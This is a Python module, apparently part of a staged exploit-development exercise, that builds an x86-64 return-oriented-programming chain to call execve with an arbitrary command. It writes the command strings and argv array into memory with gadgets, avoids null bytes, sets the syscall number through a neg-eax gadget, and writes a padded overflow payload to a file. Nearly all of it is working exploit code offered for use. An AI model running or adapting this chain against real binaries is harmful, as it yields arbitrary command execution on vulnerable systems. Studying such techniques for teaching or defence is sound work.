"""
M5 / x86-64: build_execve_chain, adapted from src/execve_chain.py.

Same design as the 32-bit version (never push a literal null qword;
produce zero values at runtime via xor; point envp at an already-written
null value rather than needing a dedicated zeroing gadget for it),
ported to the x86-64 syscall convention and the gadget set actually
available on this binary:
  - Syscall args go in rdi (pathname), rsi (argv), rdx (envp), not
    ebx/ecx/edx; the syscall instruction is `syscall`, not `int 0x80`.
  - execve's syscall number is 59 (0x3b), not 11.
  - Every stack-resident value is 8 bytes, not 4.
  - rdi/rsi/rdx all have standalone single-register pop gadgets on this
    binary with no entanglement between them (unlike the 32-bit binary's
    ebx/ecx), so no combined-gadget-finding is needed here.
  - This binary has no `inc reg; ret` gadget at all (x86-64 dropped the
    single-byte INC r32 opcode), so M2's xor+inc trick for building the
    syscall number doesn't transfer. Uses `neg eax; ret` instead (the
    only arithmetic gadget of this shape found, 3 instances): any target
    value in 1..255 can be built by popping its 32-bit two's-complement
    negative (null-byte-free, since that's mostly 0xFF bytes) and
    negating it. `neg eax` only reads/writes the low 32 bits, but the
    full 8-byte value popped onto the stack still has to be null-byte-
    free end to end -- so the unused upper 32 bits are filled with the
    same null-byte-free pattern as the lower half, not left as zero.
"""
import struct
from pwn import ELF
from gadgets import find_gadgets

JUNK = 0x4141414141414141


class ChainError(Exception):
    pass


def _has_null_byte(n):
    return b'\x00' in struct.pack('<Q', n & 0xffffffffffffffff)


def _pick(gadget_list, **filters):
    for g in gadget_list:
        if all(g.get(k) == v for k, v in filters.items()):
            return g
    return None


def _find_pop_seq(popn, reg, avoid=frozenset()):
    best = None
    for g in popn:
        if reg not in g['regs']:
            continue
        if any(r in avoid for r in g['regs'] if r != reg):
            continue
        if best is None or len(g['regs']) < len(best['regs']):
            best = g
    return best


def _emit_pop_seq(parts, popn_entry, target_reg, value):
    parts.append(struct.pack('<Q', popn_entry['addr']))
    for reg in popn_entry['regs']:
        if reg == target_reg:
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:016x} being popped contains a null byte")
            parts.append(struct.pack('<Q', value))
        else:
            parts.append(struct.pack('<Q', JUNK))


def _emit_small_value(parts, gadgets, target_reg, value):
    pop_seq = _find_pop_seq(gadgets['popn'], target_reg)
    neg32_name = {'rax': 'eax', 'rdi': 'edi', 'rsi': 'esi',
                  'rdx': 'edx', 'rbx': 'ebx', 'rcx': 'ecx'}.get(target_reg)
    neg_gadget = _pick(gadgets['neg'], reg=neg32_name)
    if not pop_seq or not neg_gadget:
        raise ChainError(f"no way to build a small value in {target_reg} "
                          f"(need a standalone pop and a `neg {neg32_name}` gadget)")

    neg_value_32 = (-value) & 0xffffffff
    full_value = (neg_value_32 << 32) | neg_value_32  # upper half discarded by
                                                        # neg's zero-extension,
                                                        # but still has to pass
                                                        # the null-byte check
    _emit_pop_seq(parts, pop_seq, target_reg, full_value)
    parts.append(struct.pack('<Q', neg_gadget['addr']))


def build_execve_chain(binary_path, command, data_addr):
    if isinstance(command, str):
        command = command.encode()
    argv_tokens = command.split(b' ')
    if any(len(t) == 0 for t in argv_tokens):
        raise ChainError("command must not have repeated/leading/trailing spaces")

    elf = ELF(binary_path, checksec=False)
    gadgets = find_gadgets(elf)

    write = _pick(gadgets['write'], dst='rdx', src='rax')
    pop_rdx = _find_pop_seq(gadgets['popn'], 'rdx')
    pop_rax = _find_pop_seq(gadgets['popn'], 'rax', avoid={'rdx'})
    xor_rax = _pick(gadgets['xor_self'], reg='rax') or _pick(gadgets['xor_self'], reg='eax')

    pop_rdi = _find_pop_seq(gadgets['popn'], 'rdi')
    pop_rsi = _find_pop_seq(gadgets['popn'], 'rsi')
    pop_rdx_final = _find_pop_seq(gadgets['popn'], 'rdx')

    syscall_addr = gadgets['syscall'][0] if gadgets['syscall'] else None

    missing = [name for name, g in [
        ('write dst=rdx,src=rax', write), ('pop rdx', pop_rdx), ('pop rax', pop_rax),
        ('xor rax,rax', xor_rax), ('pop rdi', pop_rdi), ('pop rsi', pop_rsi),
        ('syscall', syscall_addr),
    ] if not g]
    if missing:
        raise ChainError(f"missing required gadget(s): {', '.join(missing)}")

    parts = []

    def emit_write(dest_addr, value_bytes=None, zero=False):
        if _has_null_byte(dest_addr):
            raise ChainError(f"destination address 0x{dest_addr:016x} contains a null byte")
        _emit_pop_seq(parts, pop_rdx, 'rdx', dest_addr)
        if zero:
            parts.append(struct.pack('<Q', xor_rax['addr']))
        else:
            value = struct.unpack('<Q', value_bytes)[0]
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:016x} being written contains a null byte")
            _emit_pop_seq(parts, pop_rax, 'rax', value)
        parts.append(struct.pack('<Q', write['addr']))

    addr = data_addr
    token_addrs = []
    for tok in argv_tokens:
        token_addrs.append(addr)
        i = 0
        while i < len(tok):
            chunk = tok[i:i + 8]
            if len(chunk) < 8:
                chunk = chunk + b'A' * (8 - len(chunk))
            emit_write(addr, chunk)
            addr += 8
            i += 8
        term_addr = token_addrs[-1] + len(tok)
        emit_write(term_addr, zero=True)
        addr = term_addr + 8

    argv_array_addr = addr
    for ta in token_addrs:
        emit_write(addr, struct.pack('<Q', ta))
        addr += 8
    envp_zero_addr = addr
    emit_write(addr, zero=True)
    addr += 8

    _emit_pop_seq(parts, pop_rdi, 'rdi', token_addrs[0])
    _emit_pop_seq(parts, pop_rsi, 'rsi', argv_array_addr)
    _emit_pop_seq(parts, pop_rdx_final, 'rdx', envp_zero_addr)
    _emit_small_value(parts, gadgets, 'rax', 59)
    parts.append(struct.pack('<Q', syscall_addr))

    return b''.join(parts)


if __name__ == '__main__':
    import sys
    from offset_finder import find_offset

    binary, command, data_addr_hex = sys.argv[1], sys.argv[2], sys.argv[3]
    data_addr = int(data_addr_hex, 16)

    offset = find_offset(binary)
    chain = build_execve_chain(binary, command, data_addr)
    payload = b'A' * offset + chain

    with open('exploit_payload', 'wb') as f:
        f.write(payload)

    print(f"offset={offset}, chain={len(chain)} bytes, written to ./exploit_payload")
